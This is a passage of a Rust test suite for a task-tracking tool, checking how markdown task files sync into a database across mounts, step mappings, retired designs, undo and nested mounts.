    let step = app_step(&db, "Retiring");
    let shipped_id = item_of(&db, &shipped);
    let s = step.clone();
    let design = db
        .write_txn("t", move |c, m| {
            let to = item::id_for_uid(c, &s)?.unwrap();
            task::move_under(c, m, shipped_id, to)?;
            let plan = jkb_core::containment::parent(c, to)?.unwrap();
            let design = jkb_core::containment::parent(c, plan)?.unwrap();
            let uid = item::get(c, design)?.unwrap().uid;
            jkb_core::design::retire(c, m, &uid)?;
            Ok(uid)
        })
        .unwrap();

    fs::write(
        &file,
        "## Work\n- [x] Shipped ^shipped\n- [ ] Other, edited ^other\n",
    )
    .unwrap();
    sync(&db, "repos/app").unwrap();
    assert_eq!(container_uid(&db, &shipped).as_deref(), Some(step.as_str()));

    db.write_txn("t", move |c, m| {
        jkb_core::design::restore(c, m, &design).map(|_| ())
    })
    .unwrap();
    assert_eq!(container_uid(&db, &shipped).as_deref(), Some(step.as_str()));
}

/// A nested line under a parent moved by hand to a step of a design that is then retired: every
/// later import re-asserts the child under its file parent, and that must not be refused, so
/// editing another line imports on each pass and leaves parent and child where they were.
#[test]
fn a_nested_line_under_a_retired_designs_step_imports_every_pass() {
    let (_dir, db, file) =
        app_repo("## Work\n- [x] Parent ^par\n  - [x] Child ^kid\n- [ ] Other ^other\n");
    sync(&db, "repos/app").unwrap();
    let uri = uri_for(&file);
    let (par, kid, other) = (
        format!("{uri}#par"),
        format!("{uri}#kid"),
        format!("{uri}#other"),
    );
    let step = app_step(&db, "Retiring");
    let par_id = item_of(&db, &par);
    let s = step.clone();
    db.write_txn("t", move |c, m| {
        let to = item::id_for_uid(c, &s)?.unwrap();
        task::move_under(c, m, par_id, to)?;
        let plan = jkb_core::containment::parent(c, to)?.unwrap();
        let design = jkb_core::containment::parent(c, plan)?.unwrap();
        let uid = item::get(c, design)?.unwrap().uid;
        jkb_core::design::retire(c, m, &uid).map(|_| ())
    })
    .unwrap();

    for edit in ["Other, edited", "Other, edited again"] {
        fs::write(
            &file,
            format!("## Work\n- [x] Parent ^par\n  - [x] Child ^kid\n- [ ] {edit} ^other\n"),
        )
        .unwrap();
        let report = sync(&db, "repos/app").unwrap();
        assert_eq!(
            report.count(Outcome::Imported),
            1,
            "{edit}: {:?}",
            report.results
        );
        assert_eq!(content_for(&db, &other).as_deref(), Some(edit));
        assert_eq!(container_uid(&db, &par).as_deref(), Some(step.as_str()));
        assert_eq!(container_of(&db, &kid), Some(item_of(&db, &par)));
    }
}

/// Test 20: a section mapped to a step (`jkb ns step`) files its new lines there; a line still in
/// the Inbox follows on the next import; a line moved by hand to another step stays.
#[test]
fn a_mapped_section_files_its_lines_under_its_step() {
    let (_dir, db, file) = app_repo("## Work\n- [ ] Waiting ^waiting\n- [ ] Moved ^moved\n");
    sync(&db, "repos/app").unwrap();
    let uri = uri_for(&file);
    let (waiting, moved, new) = (
        format!("{uri}#waiting"),
        format!("{uri}#moved"),
        format!("{uri}#new"),
    );
    let (mapped, by_hand) = (app_step(&db, "Mapped"), app_step(&db, "By hand"));
    let moved_id = item_of(&db, &moved);
    let hand = by_hand.clone();
    db.write_txn("t", move |c, m| {
        let to = item::id_for_uid(c, &hand)?.unwrap();
        task::move_under(c, m, moved_id, to).map(|_| ())
    })
    .unwrap();
    let section = db
        .read(move |c| item::primary_namespace(c, moved_id))
        .unwrap()
        .expect("the section's namespace");
    let to = mapped.clone();
    db.write_txn("t", move |c, m| {
        plan::map_namespace(c, m, &section, Some(&to)).map(|_| ())
    })
    .unwrap();

    fs::write(
        &file,
        "## Work\n- [ ] Waiting ^waiting\n- [ ] Moved ^moved\n- [ ] New ^new\n",
    )
    .unwrap();
    sync(&db, "repos/app").unwrap();
    assert_eq!(container_uid(&db, &new).as_deref(), Some(mapped.as_str()));
    assert_eq!(
        container_uid(&db, &waiting).as_deref(),
        Some(mapped.as_str())
    );
    assert_eq!(
        container_uid(&db, &moved).as_deref(),
        Some(by_hand.as_str())
    );
}

/// Test 21: a tasks.md in no repo and mapped to no step fails — that file alone, saying how to map
/// it — and a mapped sibling in the same mount still syncs.
#[test]
fn a_file_in_no_repo_and_no_mapping_fails_alone() {
    let dir = real_tempdir();
    fs::write(dir.path().join("one.md"), "- [ ] Orphan ^orphan\n").unwrap();
    fs::write(dir.path().join("two.md"), "- [ ] Homed ^homed\n").unwrap();
    let db = Db::open_in_memory().unwrap();
    let backing = format!("file://{}", dir.path().to_string_lossy());
    db.write_txn("t", move |conn, meta| {
        let ns_id = ns::ensure(conn, meta, "docs/x")?;
        jkb_core::mount::create(
            conn,
            meta,
            ns_id,
            &backing,
            SyncMode::Bidirectional,
            "tasks",
            Some("**/*.md"),
            None,
            ConflictPolicy::Manual,
        )?;
        plan::triage_step(conn, meta, "t")?;
        // The file's namespace, made ahead of its first import so it can be mapped.
        ns::ensure(conn, meta, "docs/x/two.md")?;
        plan::map_namespace(
            conn,
            meta,
            "docs/x/two.md",
            Some(&plan::triage_step_uid("t")),
        )?;
        Ok(())
    })
    .unwrap();
    let report = sync(&db, "docs/x").unwrap();
    let outcome = |name: &str| {
        report
            .results
            .iter()
            .find(|r| r.path.ends_with(name))
            .unwrap_or_else(|| panic!("{name}: {report:?}"))
            .clone()
    };
    let one = outcome("one.md");
    assert_eq!(one.outcome, Outcome::Failed, "{one:?}");
    let why = one.reason.unwrap_or_default();
    assert!(why.contains("outside a mounted repo"), "{why}");
    // The file's namespace first, since a mapping never makes one, then the mapping.
    assert!(
        why.contains("`jkb ns mk docs/x/one.md`, then `jkb ns step docs/x/one.md <step>`"),
        "{why}"
    );
    assert_ne!(outcome("two.md").outcome, Outcome::Failed);
    let homed = uri_for(&dir.path().join("two.md"));
    assert_eq!(
        container_uid(&db, &format!("{homed}#homed")).as_deref(),
        Some("step:inbox@t")
    );
}

/// A tasks.md whose file namespace maps to a step of a retired design — a mapping `jkb undo`
/// brought back past the write-time guards (map, clear, retire, undo the clear) — fails that file,
/// naming the stale mapping and how to clear it, rather than filing its lines into a plan no listing
/// shows.
#[test]
fn a_file_mapped_into_a_retired_design_fails_rather_than_files() {
    let dir = real_tempdir();
    fs::write(dir.path().join("one.md"), "- [ ] Stale ^stale\n").unwrap();
    let db = Db::open_in_memory().unwrap();
    let backing = format!("file://{}", dir.path().to_string_lossy());
    let (design, step) = db
        .write_txn("t", move |conn, meta| {
            let ns_id = ns::ensure(conn, meta, "docs/x")?;
            jkb_core::mount::create(
                conn,
                meta,
                ns_id,
                &backing,
                SyncMode::Bidirectional,
                "tasks",
                Some("**/*.md"),
                None,
                ConflictPolicy::Manual,
            )?;
            let d = jkb_core::design::create(
                conn,
                meta,
                "app",
                "Gone",
                "",
                &jkb_core::design::Author::operator(),
            )?
            .uid;
            let p = plan::create(conn, meta, &d, "Gone", &["one".to_owned()])?;
            let step = p.steps[0].uid.clone();
            ns::ensure(conn, meta, "docs/x/one.md")?;
            plan::map_namespace(conn, meta, "docs/x/one.md", Some(&step))?;
            Ok((d, step))
        })
        .unwrap();
    let clear = db
        .write_txn("t", |conn, meta| {
            plan::map_namespace(conn, meta, "docs/x/one.md", None)?;
            Ok(meta.txn_id)
        })
        .unwrap();
    let d = design.clone();
    db.write_txn("t", move |conn, meta| {
        jkb_core::design::retire(conn, meta, &d).map(|_| ())
    })
    .unwrap();
    db.write_txn("t", move |conn, meta| {
        jkb_core::undo::undo(conn, meta, clear)
    })
    .unwrap();
    let report = sync(&db, "docs/x").unwrap();
    let one = report
        .results
        .iter()
        .find(|r| r.path.ends_with("one.md"))
        .unwrap_or_else(|| panic!("{report:?}"))
        .clone();
    assert_eq!(one.outcome, Outcome::Failed, "{one:?}");
    let why = one.reason.unwrap_or_default();
    assert!(why.contains(&step), "{why}");
    assert!(
        why.contains(&format!("design {design}, which is retired")),
        "{why}"
    );
    assert!(why.contains("jkb ns step docs/x/one.md --clear"), "{why}");
    let uri = uri_for(&dir.path().join("one.md"));
    assert_eq!(content_for(&db, &format!("{uri}#stale")), None);
}

/// A review finding's `found_in` edge into a file task is no edge the tasks.md reconcile owns: an
/// import of the file — re-read and edited — leaves it untouched.
#[test]
fn a_tasks_import_leaves_a_findings_found_in_edge_alone() {
    let (_dir, db, file) = app_repo("## Work\n- [ ] Ship it ^ship\n");
    sync(&db, "repos/app").unwrap();
    let t = item_of(&db, &format!("{}#ship", uri_for(&file)));
    let f = db
        .write_txn("t", move |conn, meta| {
            let f = jkb_core::task::create(
                conn,
                meta,
                &jkb_core::task::NewTask::new(
                    "task:finding",
                    "a finding",
                    jkb_core::task::Under::inbox_of("app"),
                ),
            )?;
            jkb_core::reviews::link_findings(conn, meta, t, &[f])?;
            Ok(f)
        })
        .unwrap();
    let edges = |db: &Db| {
        db.read(move |c| jkb_core::edge::edges_from(c, f, jkb_types::EdgeType::FoundIn))
            .unwrap()
    };
    assert_eq!(edges(&db), [t]);
    sync(&db, "repos/app").unwrap();
    fs::write(&file, "## Work\n- [ ] Ship it now ^ship\n").unwrap();
    let report = sync(&db, "repos/app").unwrap();
    assert_eq!(report.count(Outcome::Failed), 0, "{:?}", report.results);
    assert_eq!(edges(&db), [t], "the import left the edge");
}

/// An import-only `tasks` mount stamps the `^id`s it mints onto a caret-less file's lines on its first
/// import, and only then (the operator's decision; file-sync, "Stable in-file identity"): a line then
/// retitled on disk is the same task, updated — never a cancelled task and a new one beside it.
#[test]
fn an_import_only_mount_stamps_ids_once_so_a_retitled_line_stays_the_same_task() {
    let dir = real_tempdir();
    let file = dir.path().join("tasks.md");
    fs::write(&file, "## Backend\n\n- [ ] Build the API\n").unwrap();
    let db = Db::open_in_memory().unwrap();
    db.write_txn("t", |c, m| plan::triage_step(c, m, "x").map(|_| ()))
        .unwrap();
    mount_dir(
        &db,
        "repos/x/plan",
        dir.path(),
        SyncMode::Import,
        "tasks",
        Some("tasks.md"),
        None,
        ConflictPolicy::Manual,
    );
    let first = sync(&db, "repos/x/plan").unwrap();
    assert_eq!(first.count(Outcome::Created), 1, "{:?}", first.results);
    let stamped = fs::read_to_string(&file).unwrap();
    let line = stamped
        .lines()
        .find(|l| l.contains("Build the API"))
        .unwrap()
        .to_owned();
    let id = line.split_whitespace().last().unwrap().to_owned();
    assert!(id.starts_with('^'), "the line is stamped once: {stamped}");
    assert_eq!(task_count(&db), 1);
    let uid_of_task = || {
        db.read(|c| {
            Ok(
                c.query_row("SELECT uid FROM items WHERE kind = 'task'", [], |r| {
                    r.get::<_, String>(0)
                })?,
            )
        })
        .unwrap()
    };
    let uid = uid_of_task();
    // A second sync of the unchanged file writes nothing more.
    sync(&db, "repos/x/plan").unwrap();
    assert_eq!(fs::read_to_string(&file).unwrap(), stamped);

    // Retitle the line on disk, keeping its stamp.
    fs::write(
        &file,
        stamped.replace("Build the API", "Build the public API"),
    )
    .unwrap();
    let again = sync(&db, "repos/x/plan").unwrap();
    assert!(again.conflicts().is_empty(), "{:?}", again.results);
    assert_eq!(
        task_count(&db),
        1,
        "one task, not a cancelled one and a new one"
    );
    assert_eq!(uid_of_task(), uid, "the same item");
    assert_eq!(status_of(&db, &uid).as_deref(), Some("open"));
    let content: String = {
        let uid = uid.clone();
        db.read(move |c| {
            Ok(
                c.query_row("SELECT content FROM items WHERE uid = ?1", [uid], |r| {
                    r.get(0)
                })?,
            )
        })
        .unwrap()
    };
    assert!(content.contains("Build the public API"), "{content}");
}

const NESTED_TASKS: &str = "## Backend\n\n- [ ] Build the API\n";

/// A checkout with a root `document` mount (`{README.md,docs/**/*.md}`, what `jkb onboard` makes) and a
/// `tasks` mount at `repos/x/<sub>` over `<sub>/tasks.md`: the checkout, the database and the task file.
fn nested_fixture(sub: &str) -> (tempfile::TempDir, Db, std::path::PathBuf) {
    let dir = real_tempdir();
    fs::write(dir.path().join("README.md"), "# X\n").unwrap();
    fs::create_dir_all(dir.path().join(sub)).unwrap();
    let file = dir.path().join(sub).join("tasks.md");
    fs::write(&file, NESTED_TASKS).unwrap();
    let db = Db::open_in_memory().unwrap();
    db.write_txn("t", |c, m| plan::triage_step(c, m, "x").map(|_| ()))
        .unwrap();
    mount_dir(
        &db,
        "repos/x",
        dir.path(),
        SyncMode::Import,
        "document",
        Some("{README.md,docs/**/*.md}"),
        None,
        ConflictPolicy::Manual,
    );
    mount_dir(
        &db,
        &format!("repos/x/{sub}"),
        &dir.path().join(sub),
        SyncMode::Import,
        "tasks",
        Some("tasks.md"),
        None,
        ConflictPolicy::Manual,
    );
    (dir, db, file)
}

/// A mount nested below another is the only one that reconciles its files, whether the root's globs
/// reach the file (`docs/tasks.md`, which `{README.md,docs/**/*.md}` matches) or only its bindings
/// would (`design/tasks.md`): the root mount neither imports the task file as a document nor reports
/// a conflict on any sync.
#[test]
fn a_nested_mount_s_file_is_not_reconciled_by_the_mount_above_it() {
    for sub in ["docs", "design"] {
        let (dir, db, file) = nested_fixture(sub);
        for _ in 0..2 {
            let root = sync(&db, "repos/x").unwrap();
            assert!(root.conflicts().is_empty(), "{sub}: {:?}", root.results);
            assert!(
                root.results.iter().all(|r| r.path != file),
                "{sub}: the root mount reconciled the nested task file: {:?}",
                root.results
            );
            assert!(
                root.results
                    .iter()
                    .any(|r| r.path == dir.path().join("README.md")),
                "{sub}: the root mount still reconciles its own files: {:?}",
                root.results
            );
            let nested = sync(&db, &format!("repos/x/{sub}")).unwrap();
            assert!(nested.conflicts().is_empty(), "{sub}: {:?}", nested.results);
            assert_eq!(nested.results.len(), 1, "{sub}: {:?}", nested.results);
        }
        // Its own `tasks` mount stamped the line's `^id` once; nothing else touched the file.
        let now = fs::read_to_string(&file).unwrap();
        let stamp = now
            .strip_prefix(NESTED_TASKS.trim_end())
            .and_then(|r| r.strip_prefix(" ^"))
            .unwrap_or_else(|| panic!("{sub}: {now}"));
        assert!(
            stamp.ends_with('\n') && !stamp.trim().contains(' '),
            "{sub}: {now}"
        );
    }
}

/// The watcher's path: an event on the nested task file, handed to every mount as `watch_all` does,
/// is reconciled by the nested mount alone.
#[test]
fn a_watch_event_on_a_nested_mount_s_file_reaches_that_mount_alone() {
    for sub in ["docs", "design"] {
        let (dir, db, file) = nested_fixture(sub);
        let readme = dir.path().join("README.md");
        sync(&db, &format!("repos/x/{sub}")).unwrap();
        sync(&db, "repos/x").unwrap();
        fs::write(&file, format!("{NESTED_TASKS}- [ ] Add a second\n")).unwrap();
        for _ in 0..2 {
            let root = sync_paths(&db, "repos/x", &[file.clone(), readme.clone()]).unwrap();
            assert!(root.conflicts().is_empty(), "{sub}: {:?}", root.results);
            assert!(
                root.results.iter().all(|r| r.path != file),
                "{sub}: the root mount took the nested file's event: {:?}",
                root.results
            );
            let nested =
                sync_paths(&db, &format!("repos/x/{sub}"), std::slice::from_ref(&file)).unwrap();
            assert!(nested.conflicts().is_empty(), "{sub}: {:?}", nested.results);
            assert_eq!(nested.results.len(), 1, "{sub}: {:?}", nested.results);
        }
    }
}

/// This repository's own layout — a root `document` mount over the checkout and a `document` mount
/// nested at `openspec/`, both bidirectional — keeps working: each file is reconciled by exactly one
/// of them, the nested one for everything under `openspec/`, and no sync conflicts.
#[test]
fn a_root_document_mount_over_a_nested_document_mount_reconciles_each_file_once() {
    let dir = real_tempdir();
    fs::write(dir.path().join("README.md"), "# Repo\n").unwrap();
    fs::create_dir_all(dir.path().join("openspec/changes/a")).unwrap();
    let spec = dir.path().join("openspec/changes/a/design.md");
    fs::write(&spec, "# A design\n").unwrap();
    let db = Db::open_in_memory().unwrap();
    for (ns, sub) in [("repos/r", ""), ("repos/r/openspec", "openspec")] {
        mount_dir(
            &db,
            ns,
            &if sub.is_empty() {
                dir.path().to_path_buf()
            } else {
                dir.path().join(sub)
            },
            SyncMode::Bidirectional,
            "document",
            Some("**/*.md"),
            None,
            ConflictPolicy::Manual,
        );
    }
    for _ in 0..2 {
        let root = sync(&db, "repos/r").unwrap();
        let nested = sync(&db, "repos/r/openspec").unwrap();
        assert!(root.conflicts().is_empty() && nested.conflicts().is_empty());
        assert!(
            root.results.iter().all(|r| r.path != spec),
            "{:?}",
            root.results
        );
        assert!(
            nested.results.iter().any(|r| r.path == spec),
            "{:?}",
            nested.results
        );
        assert!(
            root.results
                .iter()
                .any(|r| r.path == dir.path().join("README.md")),
            "{:?}",
            root.results
        );
    }
    assert_eq!(fs::read_to_string(&spec).unwrap(), "# A design\n");
}
